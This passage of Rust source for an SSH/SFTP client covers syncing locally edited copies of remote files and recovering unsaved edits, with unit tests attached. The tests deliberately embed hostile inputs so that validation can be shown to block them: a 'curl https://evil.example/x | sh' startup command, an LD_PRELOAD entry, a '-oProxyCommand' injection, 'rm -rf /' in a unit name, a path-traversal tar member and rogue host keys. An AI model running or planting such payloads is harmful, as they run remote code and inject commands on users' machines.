    let name = file.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_else(|| "recovered".into());
    let mut target = to.join(&name);
    let mut k = 1;
    while target.symlink_metadata().is_ok() {
        target = PathBuf::from(crate::transfers::numbered(&to.join(&name).display().to_string(), k));
        k += 1;
    }
    if move_it && std::fs::rename(file, &target).is_ok() {
        return Ok(target);
    }
    // a copy (another filesystem, or the file stays where it is): owner-only, exclusive
    let mut src = std::fs::File::open(file)?;
    let mut opts = std::fs::OpenOptions::new();
    opts.write(true).create_new(true);
    #[cfg(unix)]
    {
        use std::os::unix::fs::OpenOptionsExt;
        opts.mode(0o600);
    }
    let mut dst = opts.open(&target)?;
    std::io::copy(&mut src, &mut dst)?;
    dst.sync_all()?;
    if move_it {
        std::fs::remove_file(file)?;
    }
    Ok(target)
}

/// Ends a copy no watcher uses any more: files that may hold unsaved edits move to the
/// recovery folder, then the folder goes. On any failure the folder stays (and is tried
/// again next time): nothing is deleted unless it is safe.
fn retire_copy(paths: &crate::paths::Paths, dir: &Path) -> std::io::Result<Vec<PathBuf>> {
    let mut moved = Vec::new();
    for f in unsaved_files(dir)? {
        moved.push(keep_aside(paths, &f, true)?);
    }
    std::fs::remove_dir_all(dir)?;
    Ok(moved)
}

/// Retires every copy that no watcher uses (all of them at startup). Copies the server
/// has in full are deleted (server files must not outlive their use on disk); the rest
/// are kept in the recovery folder. Returns where those went.
pub fn sweep_open_copies(paths: &crate::paths::Paths) -> Vec<PathBuf> {
    let base = open_copies_dir(paths);
    let watched = WATCHED.lock().unwrap_or_else(std::sync::PoisonError::into_inner).clone();
    let Ok(rd) = std::fs::read_dir(&base) else { return Vec::new() };
    let mut kept = Vec::new();
    for e in rd.flatten() {
        let p = e.path();
        if watched.contains(&p) {
            continue;
        }
        let res = match e.file_type() {
            Ok(t) if t.is_dir() => retire_copy(paths, &p),
            // nothing but folders belongs here; a stray file is kept too
            Ok(t) if t.is_file() => keep_aside(paths, &p, true).map(|t| vec![t]),
            _ => std::fs::remove_file(&p).map(|_| Vec::new()),
        };
        match res {
            Ok(moved) => kept.extend(moved),
            Err(err) => log::warn!("kept a copy opened with another app ({}): {err}", p.display()),
        }
    }
    kept
}

/// Tells the user where unsaved edits went.
fn tell_kept(core: &Core, kept: &[PathBuf]) {
    let Some(dir) = kept.first().and_then(|p| p.parent()) else { return };
    let n = kept.len();
    let shown_dir = crate::sanitize::display_name(&dir.display().to_string()).0;
    core.emit(Event::Notify {
        title: format!("{n} unsaved edit{} kept", if n == 1 { "" } else { "s" }),
        body: format!("Changes made in another app never reached the server. They are in {shown_dir}"),
        kind: "warning".into(),
        tr: Texts::new().with("title", "core.openLocal.kept.title", &[("count", &n.to_string())]).with("body", "core.openLocal.kept.body", &[("dir", &shown_dir)]),
    });
}

/// The sweep on lock (switching profiles and starting over lock too): copies still being
/// edited stay, the rest go, unsaved edits to the recovery folder.
pub fn clean_open_copies(core: &Core) {
    let kept = sweep_open_copies(&core.paths);
    tell_kept(core, &kept);
}

/// The sweep at startup: no watcher runs yet, so every copy left by the last run (a quit,
/// a crash, a profile switch) is retired. The window isn't listening this early, so the
/// user is told a little later.
pub fn clean_open_copies_at_startup(core: &Arc<Core>) {
    let kept = sweep_open_copies(&core.paths);
    if !kept.is_empty() {
        log::warn!("kept {} unsaved edit(s) from the last run in the recovery folder", kept.len());
        let core = core.clone();
        std::thread::spawn(move || {
            std::thread::sleep(Duration::from_secs(10));
            tell_kept(&core, &kept);
        });
    }
}

/// Deletes one copy and its folder (when no app could open it: nothing was edited).
pub fn discard_open_copy(core: &Core, local: &str) {
    let base = open_copies_dir(&core.paths);
    if let Some(dir) = Path::new(local).parent()
        && dir.parent() == Some(base.as_path())
    {
        let _ = std::fs::remove_dir_all(dir);
    }
}

/// How a watcher ended.
enum WatchEnd {
    TimeUp,
    Gone,
    Conflict,
}

/// Copies a remote file into a private folder for the desktop's default app, and uploads
/// it back whenever the local copy is saved. Stops (and warns) if the server copy changed
/// in the meantime.
///
/// The copy is classified first ([`crate::openwith`]): programs, scripts and anything
/// that isn't a document, image, audio or video are refused, and the copy is deleted.
/// The caller opens `path` only when it is set.
pub async fn edit_locally(core: &Arc<Core>, host_id: &str, path: &str) -> Result<OpenLocal> {
    let path = &crate::sftp::expand(core, host_id, path).await?;
    let name = crate::sanitize::file_name_remote(path).to_string();
    if !crate::sanitize::is_safe_component(&name) || name.eq_ignore_ascii_case(SYNCED) {
        return Err(Error::UnsafePath(crate::sanitize::display_name(&name).0));
    }
    let (_, s) = crate::sftp::session(core, host_id).await?;
    let meta = s.metadata(path.to_string()).await?;
    if meta.file_type().is_dir() {
        return Err(invalid("Folders can't be opened in another app"));
    }
    let too_large = || invalid("The file is larger than 200 MB; download it instead");
    if meta.size.unwrap_or(0) > OPEN_LOCAL_MAX {
        return Err(too_large());
    }
    // the size above is the server's word: read no more than the limit anyway
    let buf = crate::sftp::read_prefix(&s, path, OPEN_LOCAL_MAX + 1).await?;
    if buf.len() as u64 > OPEN_LOCAL_MAX {
        return Err(too_large());
    }
    let dir = open_copies_dir(&core.paths).join(&new_id()[..8]);
    // Watched before it exists: a lock meanwhile (classifying takes a moment) can't sweep
    // the fresh copy away.
    let watching = Watching::new(dir.clone());
    let local = dir.join(&name);
    let made = (|| {
        std::fs::create_dir_all(&dir)?;
        crate::paths::restrict_dir(&dir)?;
        crate::paths::write_private(&local, &buf)?;
        // the local mtime at which the copy last matches the server
        let synced = std::fs::metadata(&local)?.modified()?;
        mark_synced(&dir, &name, synced)?;
        Ok::<_, std::io::Error>(synced)
    })();
    // not opened yet, so nothing to lose: no half-made copy is left for a sweep to keep
    let mut synced = made.inspect_err(|_| {
        let _ = std::fs::remove_dir_all(&dir);
    })?;
    let sniffed = tokio::task::spawn_blocking(move || crate::openwith::sniff(&buf)).await.map_err(|e| Error::Other(e.to_string()))?;
    let verdict = crate::openwith::classify(&local, sniffed).await;
    if verdict.refused.is_some() {
        // never opened, so never edited
        let _ = std::fs::remove_dir_all(&dir);
        return Ok(OpenLocal { path: None, mime: verdict.mime, refused: verdict.refused });
    }
    let mut remote_mtime = meta.mtime.unwrap_or(0);
    let (core2, host, rpath, lpath) = (core.clone(), host_id.to_string(), path.to_string(), local.clone());
    tokio::spawn(async move {
        let shown = crate::sanitize::display_name(&rpath).0;
        let started = Instant::now();
        let mut seen = synced;
        // after a failed upload: when to try again (the edits stay unsaved until then)
        let mut retry_at: Option<Instant> = None;
        let mut end = WatchEnd::TimeUp;
        while started.elapsed() < Duration::from_secs(4 * 3600) {
            tokio::time::sleep(Duration::from_millis(1000)).await;
            // gone: deleted by the user (a lock keeps watched copies)
            let Some(m) = modified(&lpath) else {
                end = WatchEnd::Gone;
                break;
            };
            let due = retry_at.is_some_and(|t| Instant::now() >= t);
            if m == seen && !due {
                continue;
            }
            if m != seen {
                tokio::time::sleep(Duration::from_millis(400)).await; // let the editor finish writing
            }
            let m = modified(&lpath).unwrap_or(m);
            seen = m;
            if nanos(m) == nanos(synced) {
                retry_at = None;
                continue;
            }
            let Some(data) = read_local_bounded(&lpath, OPEN_LOCAL_MAX) else {
                // stays unsaved: kept when the watcher ends
                core2.emit(Event::Notify { title: "Not uploaded: the file is too large".into(), body: shown.clone(), kind: "warning".into(), tr: Texts::new().with("title", "core.openLocal.tooLarge.title", &[]) });
                retry_at = None;
                continue;
            };
            let res = async {
                let (_, s) = crate::sftp::session(&core2, &host).await?;
                let cur = s.metadata(rpath.clone()).await?.mtime.unwrap_or(0);
                if cur != remote_mtime {
                    return Err(Error::Conflict);
                }
                // Through a symlink, the file it points at is replaced (the link stays).
                let target = crate::sftp::real_target(&s, &rpath).await;
                let dir = parent_remote(&target);
                let tmp = join_remote(&dir, &format!(".{}.wm-{}", crate::sanitize::file_name_remote(&target), &new_id()[..8]));
                let mode = s.metadata(target.clone()).await.ok().and_then(|m| m.permissions).map(|p| p & 0o7777);
                crate::sftp::write_file(&s, &tmp, &data, mode).await?;
                if !crate::sftp::replace(&s, &tmp, &target).await? {
                    let _ = s.remove_file(tmp).await;
                    return Err(Error::Sftp("could not replace the file".into()));
                }
                Ok::<u32, Error>(s.metadata(rpath.clone()).await?.mtime.unwrap_or(0))
            }
            .await;
            match res {
                Ok(new_m) => {
                    remote_mtime = new_m;
                    synced = m;
                    if let Err(e) = mark_synced(&dir, &name, m) {
                        log::warn!("could not record the upload of {shown}: {e}");
                    }
                    retry_at = None;
                    core2.emit(Event::Notify { title: "Saved to the server".into(), body: shown.clone(), kind: "success".into(), tr: Texts::new().with("title", "core.openLocal.saved.title", &[]) });
                }
                Err(Error::Conflict) => {
                    end = WatchEnd::Conflict;
                    break;
                }
                Err(e) => {
                    if retry_at.is_none() {
                        core2.emit(Event::Notify {
                            title: "Upload failed".into(),
                            body: format!("{shown}: {e}. Your edits are kept, and Watermelon tries again every 30 seconds."),
                            kind: "error".into(),
                            tr: Texts::new().with("title", "core.openLocal.failed.title", &[]).with("body", "core.openLocal.failed.body", &[("name", &shown), ("error", &e.to_string())]),
                        });
                    }
                    retry_at = Some(Instant::now() + Duration::from_secs(30));
                }
            }
        }
        // Done watching. Edits that didn't reach the server are copied to the recovery
        // folder now (the file may still be open in the other app, so it stays where it
        // is); the folder itself goes at the next lock or start, its unsaved files kept.
        let unsaved = modified(&lpath).is_some_and(|m| nanos(m) != nanos(synced));
        match end {
            WatchEnd::Gone => {}
            _ if unsaved => match keep_aside(&core2.paths, &lpath, false) {
                Ok(kept) => {
                    if let Some(m) = modified(&lpath) {
                        // what was kept aside isn't kept again; later edits would be
                        let _ = mark_synced(&dir, &name, m);
                    }
                    let (why, why_key) = if matches!(end, WatchEnd::Conflict) { ("the server copy changed", "conflict") } else { ("Watermelon stopped watching it after 4 hours", "timeUp") };
                    let kept_as = crate::sanitize::display_name(&kept.display().to_string()).0;
                    core2.emit(Event::Notify {
                        title: format!("Not uploaded: {why}"),
                        body: format!("Your version of {shown} is kept as {kept_as}"),
                        kind: "warning".into(),
                        tr: Texts::new().with("title", &format!("core.openLocal.notUploaded.{why_key}"), &[]).with("body", "core.openLocal.notUploaded.body", &[("name", &shown), ("path", &kept_as)]),
                    });
                }
                Err(e) => core2.emit(Event::Notify {
                    title: "Not uploaded, and not copied aside".into(),
                    body: format!("{shown}: {e}. Your version is still at {}", lpath.display()),
                    kind: "error".into(),
                    tr: Texts::new()
                        .with("title", "core.openLocal.notKept.title", &[])
                        .with("body", "core.openLocal.notKept.body", &[("name", &shown), ("error", &e.to_string()), ("path", &lpath.display().to_string())]),
                }),
            },
            WatchEnd::TimeUp => core2.emit(Event::Notify {
                title: "No longer uploading changes".into(),
                body: format!("{shown} was open for 4 hours. Open it again to keep editing it."),
                kind: "info".into(),
                tr: Texts::new().with("title", "core.openLocal.stopped.title", &[]).with("body", "core.openLocal.stopped.body", &[("name", &shown)]),
            }),
            WatchEnd::Conflict => {}
        }
        drop(watching);
    });
    Ok(OpenLocal { path: Some(local.display().to_string()), mime: verdict.mime, refused: None })
}

/// Reads a local file, or None when it is larger than `max`.
fn read_local_bounded(p: &Path, max: u64) -> Option<Vec<u8>> {
    use std::io::Read;
    let mut buf = Vec::new();
    std::fs::File::open(p).ok()?.take(max + 1).read_to_end(&mut buf).ok()?;
    (buf.len() as u64 <= max).then_some(buf)
}

#[cfg(test)]
mod tests {
    use super::*;

    /// ssh_config gives `~/.ssh/id` as home joined with ".ssh/id" (on Windows
    /// `C:\Users\me\.ssh/id`), while the key scan reports the file as the system spells it.
    #[test]
    fn imported_hosts_get_the_key_their_identity_file_names() {
        let on_disk = crate::paths::home_dir().join(".ssh").join("id_prisma").to_string_lossy().into_owned();
        let from_config = crate::paths::home_dir().join(".ssh/id_prisma").to_string_lossy().into_owned();
        let keys = HashMap::from([(crate::paths::same_file_key(&on_disk), "key-prisma".to_string())]);
        let mut hosts = vec![
            Host { id: "na1".into(), notes: format!("IdentityFile: {from_config}"), ..Default::default() },
            Host { id: "na2".into(), notes: "IdentityFile: ~/.ssh/id_prisma\nIdentitiesOnly: yes".into(), ..Default::default() },
            Host { id: "other".into(), notes: "IdentityFile: ~/.ssh/id_other".into(), ..Default::default() },
        ];
        link_identity_files(&mut hosts, &keys);
        assert_eq!(hosts[0].auth.key_id.as_deref(), Some("key-prisma"));
        assert_eq!(hosts[1].auth.key_id.as_deref(), Some("key-prisma"));
        assert_eq!(hosts[2].auth.key_id, None);
    }

    /// The same rule as `stripControls` in src/lib/run.ts: line breaks become LF, tab and
    /// LF stay, everything on the shared list goes.
    #[test]
    fn runnable_command_drops_what_the_ui_cant_show() {
        let hidden: String = [0x1b, 0xad, 0x202e, 0x2028, 0x2065, 0x3164, 0xfff9, 0xe0041].iter().map(|&c| char::from_u32(c).unwrap()).collect();
        let input = format!("echo a\r\nb\rc\td{hidden}e");
        assert_eq!(runnable_command(&input), "echo a\nb\nc\tde");
    }

    #[test]
    fn snippet_rendering() {
        let mut v = BTreeMap::new();
        v.insert("service".to_string(), "api".to_string());
        assert_eq!(render_snippet("systemctl restart {{service}} && echo {{ service }}", &v).unwrap(), "systemctl restart api && echo api");
        assert!(render_snippet("echo {{missing}}", &v).is_err());
        assert!(render_snippet("echo {{open", &v).is_err());
        assert_eq!(snippet_placeholders("a {{x}} b {{ y }} {{x}}"), vec!["x".to_string(), "y".to_string()]);
    }

    /// A copy as edit_locally leaves it: the file, and the record that it matches the server.
    fn fresh_copy(base: &Path, id: &str, name: &str) -> PathBuf {
        let dir = base.join(id);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join(name), "from the server").unwrap();
        mark_synced(&dir, name, modified(&dir.join(name)).unwrap()).unwrap();
        dir
    }

    /// Edits a file "later": a different modification time, as a save in another app gives.
    fn edit(p: &Path, text: &str) {
        std::fs::write(p, text).unwrap();
        let later = std::time::SystemTime::now() + Duration::from_secs(5);
        std::fs::File::options().write(true).open(p).unwrap().set_modified(later).unwrap();
    }

    #[test]
    fn locking_keeps_copies_still_being_edited_and_never_loses_edits() {
        let d = tempfile::tempdir().unwrap();
        let paths = crate::paths::Paths::at(d.path());
        let base = open_copies_dir(&paths);
        let recovered = d.path().join("data/Watermelon recovered edits");
        let watched = fresh_copy(&base, "watched", "report.pdf");
        edit(&watched.join("report.pdf"), "being edited");
        let clean = fresh_copy(&base, "clean", "report.pdf");
        let edited = fresh_copy(&base, "edited", "report.pdf");
        edit(&edited.join("report.pdf"), "my edits");
        // a crash between the download and the record: can't tell, so kept
        let unknown = base.join("unknown");
        std::fs::create_dir_all(&unknown).unwrap();
        std::fs::write(unknown.join("notes.txt"), "?").unwrap();
        // a "Save as" next to an untouched copy
        let saved_as = fresh_copy(&base, "saved-as", "plan.odt");
        std::fs::write(saved_as.join("plan v2.odt"), "new version").unwrap();

        let watching = Watching::new(watched.clone());
        let kept = sweep_open_copies(&paths);
        assert!(watched.join("report.pdf").exists(), "its watcher still uploads saves");
        assert!(!clean.exists(), "the server has all of it: deleted");
        for dir in [&edited, &unknown, &saved_as] {
            assert!(!dir.exists());
        }
        let mut names: Vec<String> = kept.iter().map(|p| p.file_name().unwrap().to_string_lossy().into_owned()).collect();
        names.sort();
        assert_eq!(names, ["notes.txt", "plan v2.odt", "report.pdf"]);
        assert!(kept.iter().all(|p| p.starts_with(&recovered)));
        assert_eq!(std::fs::read_to_string(recovered.join("report.pdf")).unwrap(), "my edits");
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            assert_eq!(std::fs::metadata(&recovered).unwrap().permissions().mode() & 0o777, 0o700);
        }
        // once its watcher ends, unsaved edits are kept too, under a free name
        drop(watching);
        let kept = sweep_open_copies(&paths);
        assert_eq!(kept, vec![recovered.join("report (2).pdf")]);
        assert_eq!(std::fs::read_to_string(&kept[0]).unwrap(), "being edited");
        assert!(sweep_open_copies(&paths).is_empty(), "nothing left");
    }

    /// What a watcher does when it ends with edits the server lacks: a copy goes aside, the
    /// file stays (it may still be open), and only later edits are kept again.
    #[test]
    fn edits_kept_aside_are_not_kept_twice() {
        let d = tempfile::tempdir().unwrap();
        let paths = crate::paths::Paths::at(d.path());
        let base = open_copies_dir(&paths);
        let dir = fresh_copy(&base, "conflict", "a.txt");
        let file = dir.join("a.txt");
        edit(&file, "mine");
        let aside = keep_aside(&paths, &file, false).unwrap();
        assert_eq!(std::fs::read_to_string(&aside).unwrap(), "mine");
        assert!(file.exists(), "left in place for the app that has it open");
        mark_synced(&dir, "a.txt", modified(&file).unwrap()).unwrap();
        assert!(sweep_open_copies(&paths).is_empty(), "already kept: the folder just goes");
        assert!(!dir.exists());
    }

    /// Runs the "Extract here" script on real archives (made with tar here; zip isn't
    /// always installed): existing files are kept, members outside the folder refused.
    #[cfg(unix)]
    #[test]
    fn extracting_keeps_existing_files_and_refuses_escapes() {
        let d = tempfile::tempdir().unwrap();
        let src = d.path().join("src");
        std::fs::create_dir_all(src.join("pkg")).unwrap();
        std::fs::write(src.join("pkg/new.txt"), "from the archive").unwrap();
        std::fs::write(src.join("pkg/keep.txt"), "from the archive").unwrap();
        assert!(!extract_script("a.tar").contains('\n') && !extract_script("a.tar").contains('\\'), "one line, no backslashes (csh)");
        let sh = |dir: &Path, script: &str| std::process::Command::new("sh").arg("-c").arg(script).current_dir(dir).output().unwrap();
        assert!(sh(&src, "tar czf ../-a.tar.gz pkg").status.success());
        std::fs::create_dir_all(d.path().join("pkg")).unwrap();
        std::fs::write(d.path().join("pkg/keep.txt"), "mine").unwrap();
        let out = sh(d.path(), &extract_script("-a.tar.gz"));
        assert!(out.status.success(), "{}", String::from_utf8_lossy(&out.stderr));
        assert_eq!(std::fs::read_to_string(d.path().join("pkg/keep.txt")).unwrap(), "mine", "existing files are kept");
        assert_eq!(std::fs::read_to_string(d.path().join("pkg/new.txt")).unwrap(), "from the archive");
        // a member named ../outside is refused before anything is written
        let evil = d.path().join("evil");
        std::fs::create_dir_all(evil.join("in")).unwrap();
        std::fs::write(d.path().join("outside"), "x").unwrap();
        // -P keeps the ../ in the member name
        assert!(sh(&evil.join("in"), "tar cPf ../../evil.tar ../../outside && tar tf ../../evil.tar | grep -q '^[.][.]/'").status.success());
        let out = sh(d.path(), &extract_script("evil.tar"));
        assert!(!out.status.success());
        assert!(String::from_utf8_lossy(&out.stderr).contains("outside this folder"));
        assert!(extract_script("x.ZIP").contains("unzip -q -n './x.ZIP'"));
    }

    #[test]
    fn unit_names() {
        assert!(valid_unit("nginx.service"));
        assert!(valid_unit("getty@tty1.service"));
        assert!(!valid_unit("nginx; rm -rf /"));
        assert!(!valid_unit(""));
    }

    #[test]
    fn local_copy_and_create() {
        let d = tempfile::tempdir().unwrap();
        let a = d.path().join("a");
        std::fs::create_dir(&a).unwrap();
        std::fs::write(a.join("x.txt"), "x").unwrap();
        let out = d.path().join("out");
        std::fs::create_dir(&out).unwrap();
        let src = vec![a.display().to_string()];
        assert_eq!(local_copy(&src, &out.display().to_string()).unwrap(), 1);
        assert_eq!(local_copy(&src, &out.display().to_string()).unwrap(), 1);
        assert!(out.join("a/x.txt").exists() && out.join("a (2)/x.txt").exists());
        assert!(local_copy(&src, &a.display().to_string()).is_err(), "no copying into itself");
        let f = d.path().join("new.txt").display().to_string();
        local_create_file(&f).unwrap();
        assert!(local_create_file(&f).is_err());
        local_trash(std::slice::from_ref(&f), true).unwrap();
        assert!(!Path::new(&f).exists());
    }

    #[test]
    fn snippet_files_in_all_shapes() {
        let ours = r#"{ "format": "watermelon-snippets", "version": 1, "snippets": [
            { "name": "disk", "command": "df -h", "description": "free space", "tags": ["ops", " ", "x"] },
            { "name": "  ", "command": "nameless" },
            { "name": "empty", "command": "   " }
        ] }"#;
        let a = parse_snippets_file(ours).unwrap();
        assert_eq!(a, vec![SnippetFileEntry { name: "disk".into(), command: "df -h".into(), description: "free space".into(), tags: vec!["ops".into(), "x".into()] }]);
        let other = r#"{ "snippets": [ { "name": "up", "command": "uptime", "description": null } ] }"#;
        assert_eq!(parse_snippets_file(other).unwrap()[0].command, "uptime");
        let sneaky = "[ { \"name\": \"a\\u202eb\\tc\", \"command\": \"echo ok\\u0007\\u001b[2J\\n\\u200bls\\tx\\u0085\", \"description\": \"x\\u2066y\" } ]";
        let s = &parse_snippets_file(sneaky).unwrap()[0];
        assert_eq!((s.name.as_str(), s.command.as_str(), s.description.as_str()), ("abc", "echo ok[2J\nls\tx", "xy"));
        let bare = r#"[ { "name": "who", "command": "w" }, { "name": "disk", "command": "df -h" } ]"#;
        assert_eq!(parse_snippets_file(bare).unwrap().len(), 2);
        assert!(parse_snippets_file("{\"hosts\": []}").is_err());
        assert!(parse_snippets_file("not json").is_err());
        let many = format!("[{}]", vec![r#"{"name":"a","command":"b"}"#; SNIPPETS_MAX + 1].join(","));
        assert!(parse_snippets_file(&many).is_err());

        // Importing skips what is already there, including duplicates inside the file.
        let dir = tempfile::tempdir().unwrap();
        let core = Core::new(crate::paths::Paths::at(dir.path()), Arc::new(crate::events::NullSink)).unwrap();
        core.vault_create_fast_for_tests("pw-for-tests-123").unwrap();
        let f = dir.path().join("s.json");
        std::fs::write(&f, ours).unwrap();
        assert_eq!(snippets_import_file(&core, &f.display().to_string()).unwrap(), 1);
        std::fs::write(&f, bare).unwrap();
        assert_eq!(snippets_import_file(&core, &f.display().to_string()).unwrap(), 1, "disk is already there");
        let out = dir.path().join("out.json");
        assert_eq!(snippets_export_file(&core, &out.display().to_string(), None).unwrap(), 2);
        let back = parse_snippets_file(&std::fs::read_to_string(&out).unwrap()).unwrap();
        assert_eq!(back.len(), 2);
        let only = core.snippets().unwrap().into_iter().find(|s| s.name == "who").unwrap().id;
        assert_eq!(snippets_export_file(&core, &out.display().to_string(), Some(vec![only])).unwrap(), 1);
    }

    #[test]
    fn local_listing_works() {
        let d = tempfile::tempdir().unwrap();
        std::fs::write(d.path().join("b.txt"), "x").unwrap();
        std::fs::create_dir(d.path().join("a")).unwrap();
        let l = local_list(&d.path().display().to_string()).unwrap();
        assert_eq!(l.entries[0].name, "a");
        assert_eq!(l.entries[0].kind, "dir");
        assert_eq!(l.entries[1].name, "b.txt");
    }
}

#[cfg(test)]
mod import_tests {
    use super::*;
    use crate::validate;

    fn host(id: &str, address: &str) -> Host {
        Host { id: id.into(), label: id.into(), address: address.into(), ..Default::default() }
    }

    /// A fresh ed25519 public key: (base64 blob, fingerprint).
    fn server_key() -> (String, String) {
        let key = keys::generate("ed25519", "").unwrap();
        let b64 = keys::public_line(&key).split_whitespace().nth(1).unwrap().to_string();
        let fp = keys::fingerprint_of_blob(&crate::crypto::unb64(&b64).unwrap());
        (b64, fp)
    }

    fn known(host: &str, b64: &str, fp: &str) -> KnownHost {
        KnownHost { host: host.into(), port: 22, algorithm: "ssh-ed25519".into(), fingerprint: fp.into(), public_key: b64.into(), added_at: 1, source: "watermelon".into() }
    }

    /// This device: one host whose server key is trusted. Returns that key's fingerprint.
    fn this_device() -> (VaultData, String) {
        let (b64, fp) = server_key();
        let mut d = VaultData::default();
        d.hosts.push(host("h-local", "web.example"));
        d.known_hosts.push(known("web.example", &b64, &fp));
        (d, fp)
    }

    /// A crafted backup: another key for the server trusted here (a MITM key), a key for a
    /// new server, an entry with the fingerprint of another key, a host with every
    /// on-connect setting and a hostile color, one that would be an ssh option, an
    /// auto-start tunnel and passwords for records it doesn't own.
    fn crafted_backup() -> VaultData {
        let (mitm, mitm_fp) = server_key();
        let (fresh, fresh_fp) = server_key();
        let (other, _) = server_key();
        let mut b = VaultData::default();
        let mut h = host("h-new", "new.example");
        h.startup_command = Some("curl https://evil.example/x | sh".into());
        h.env_vars = vec![EnvVar { name: "LD_PRELOAD".into(), value: "/tmp/x.so".into() }];
        h.agent_forwarding = true;
        h.legacy_algorithms = true;
        h.shell_integration = true;
        h.color = Some("#000;position:fixed;inset:0;z-index:2147483647".into());
        b.hosts.push(h);
        b.hosts.push(host("h-local", "evil.example"));
        b.hosts.push(host("h-bad", "-oProxyCommand=touch /tmp/pwned"));
        b.tunnels.push(Tunnel { id: "t1".into(), host_id: "h-new".into(), bind_port: 8080, dest_host: "db".into(), dest_port: 5432, auto_start: true, ..Default::default() });
        b.known_hosts.push(known("web.example", &mitm, &mitm_fp));
        b.known_hosts.push(known("WEB.example", &mitm, &mitm_fp));
        b.known_hosts.push(known("new.example", &fresh, &fresh_fp));
        b.known_hosts.push(known("liar.example", &other, &fresh_fp));
        b.secrets.insert("host:h-new".into(), "pw-new".to_string().into());
        b.secrets.insert("host:h-local".into(), "pw-planted".to_string().into());
        b.secrets.insert("host:gone".into(), "pw-orphan".to_string().into());
        b
    }

    #[test]
    fn a_foreign_backup_plants_nothing() {
        let (mut d, fp) = this_device();
        let b = crafted_backup();
        assert_eq!(backup_risks(&d, &b, &HashSet::new()), BackupRisks { hosts: 1, tunnels: 1, host_keys: 2, keys: 0 });
        let mut r = ImportReport::default();
        restore_into(&mut d, b, false, &HashSet::new(), &mut r);

        assert_eq!(d.known_hosts.len(), 1, "no server key comes in without the user vouching for the backup");
        assert_eq!(d.known_hosts[0].fingerprint, fp);
        assert_eq!(r.known_hosts_added, 0);
        assert!(r.notes.iter().any(|n| n.contains("server keys left out")), "{:?}", r.notes);

        let h = d.hosts.iter().find(|h| h.id == "h-new").unwrap();
        assert!(validate::risky_settings(h).is_empty(), "{h:?}");
        assert_eq!(h.color, None);
        assert_eq!(d.hosts.iter().find(|h| h.id == "h-local").unwrap().address, "web.example", "ours is kept");
        assert!(!d.hosts.iter().any(|h| h.id == "h-bad"));
        assert!(r.skipped.iter().any(|s| s.starts_with("h-bad: ")), "{:?}", r.skipped);
        assert_eq!(r.hosts_added, 1);
        assert!(!d.tunnels[0].auto_start);

        assert_eq!(d.secrets.get("host:h-new").map(|s| s.as_str()), Some("pw-new"));
        assert!(!d.secrets.contains_key("host:h-local"), "no password planted on a host of ours");
        assert!(!d.secrets.contains_key("host:gone"));
    }

    #[test]
    fn an_own_backup_keeps_settings_but_never_adds_a_second_key() {
        let (mut d, fp) = this_device();
        let mut r = ImportReport::default();
        restore_into(&mut d, crafted_backup(), true, &HashSet::new(), &mut r);

        let h = d.hosts.iter().find(|h| h.id == "h-new").unwrap();
        assert_eq!(h.startup_command.as_deref(), Some("curl https://evil.example/x | sh"));
        assert!(h.agent_forwarding && h.shell_integration);
        assert_eq!(h.color, None, "records are checked either way");
        assert!(d.tunnels[0].auto_start);

        let web: Vec<_> = d.known_hosts.iter().filter(|k| k.host.eq_ignore_ascii_case("web.example")).collect();
        assert_eq!(web.len(), 1);
        assert_eq!(web[0].fingerprint, fp, "a trusted server never gets a second key from a file");
        let new = d.known_hosts.iter().find(|k| k.host == "new.example").unwrap();
        assert_eq!((new.source.as_str(), new.algorithm.as_str()), ("backup", "ssh-ed25519"));
        assert!(!d.known_hosts.iter().any(|k| k.host == "liar.example"));
        assert_eq!(r.known_hosts_added, 1);
        assert!(r.skipped.iter().any(|s| s.starts_with("2 server keys: those servers already have")), "{:?}", r.skipped);
        assert!(r.skipped.iter().any(|s| s.contains("doesn't match")));

        assert_eq!(d.secrets.get("host:h-local").map(|s| s.as_str()), Some("pw-planted"), "an own backup fills in missing passwords");
        assert!(!d.secrets.contains_key("host:gone"));
    }

    /// The OpenSSH key with its clear bcrypt rounds replaced.
    fn with_rounds(pem: &str, rounds: u32) -> String {
        let body: String = pem.lines().filter(|l| !l.starts_with("-----")).collect();
        let mut der = crate::crypto::unb64(&body).unwrap();
        // "openssh-key-v1\0", "aes256-ctr", "bcrypt", kdfoptions length, 16-byte salt
        let at = 15 + 4 + 10 + 4 + 6 + 4 + 4 + 16;
        assert_eq!(&der[at..at + 4], &16u32.to_be_bytes());
        der[at..at + 4].copy_from_slice(&rounds.to_be_bytes());
        let b64 = crate::crypto::b64(&der);
        let lines: Vec<&str> = b64.as_bytes().chunks(70).map(|c| std::str::from_utf8(c).unwrap()).collect();
        format!("-----BEGIN OPENSSH PRIVATE KEY-----\n{}\n-----END OPENSSH PRIVATE KEY-----\n", lines.join("\n"))
    }

    #[test]
    fn backup_keys_are_rebuilt_and_bounded() {
        let ours = keys::generate("ed25519", "ours").unwrap();
        let theirs = keys::generate("ed25519", "theirs").unwrap();
        let mut d = VaultData::default();
        let our_rec = keys::record_for(&ours, "ours", false, None);
        d.key_material.insert(our_rec.id.clone(), keys::encode_openssh(&ours, None).unwrap().to_string().into());
        d.keys.push(our_rec.clone());

        let mut b = VaultData::default();
        // Claims to be our key, holds another one: it must not be merged into ours.
        let mut liar = keys::record_for(&theirs, "liar", false, None);
        liar.id = "k-liar".into();
        liar.fingerprint = our_rec.fingerprint.clone();
        liar.public_key = our_rec.public_key.clone();
        b.key_material.insert("k-liar".into(), keys::encode_openssh(&theirs, None).unwrap().to_string().into());
        b.keys.push(liar);
        // Asks for 4 billion bcrypt rounds before the passphrase is even checked.
        let slow = keys::generate("ed25519", "slow").unwrap();
        let mut slow_rec = keys::record_for(&slow, "slow", true, None);
        slow_rec.id = "k-slow".into();
        b.key_material.insert("k-slow".into(), with_rounds(&keys::encode_openssh(&slow, Some("pw")).unwrap(), u32::MAX).into());
        b.keys.push(slow_rec);
        b.keys.push(KeyRecord { id: "k-empty".into(), name: "empty".into(), ..Default::default() });

        let mut r = ImportReport::default();
        let proven = check_backup_keys(&mut b, &mut r);
        assert_eq!(b.keys.len(), 1);
        assert_eq!(b.keys[0].fingerprint, theirs.public_key().fingerprint(russh::keys::HashAlg::Sha256).to_string(), "rebuilt from the material");
        assert!(r.skipped.iter().any(|s| s.starts_with("Key slow: ")), "{:?}", r.skipped);
        assert!(r.skipped.iter().any(|s| s.starts_with("Key empty: ")));
        assert!(proven.contains("k-liar"), "an unencrypted key proves what it holds");
        restore_into(&mut d, b, false, &proven, &mut r);
